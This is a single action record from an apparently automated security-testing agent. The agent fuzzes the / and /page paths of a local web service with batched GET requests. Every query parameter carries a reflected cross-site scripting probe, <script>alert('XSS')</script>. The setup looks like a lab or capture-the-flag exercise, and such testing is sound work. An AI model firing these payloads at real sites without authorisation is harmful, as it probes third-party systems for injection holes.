# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to single do_http_request if batch fails","directly_call_identifier":"root_path_xss_fuzz","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32826","concurrent":5,"keyword":"XSS","max-body-size":8192,"method":"GET","paths":"/\n/page","query-params":"name=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026q=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026search=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026id=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026input=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026value=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026msg=\u003cscript\u003ealert('XSS')\u003c/script\u003e\u0026text=\u003cscript\u003ealert('XSS')\u003c/script\u003e","timeout":10},"next_movements":[{"content":"根路径 / 与 /page GET参数XSS反射测试","id":"root_path_xss_mapping","op":"doing"}]}
```

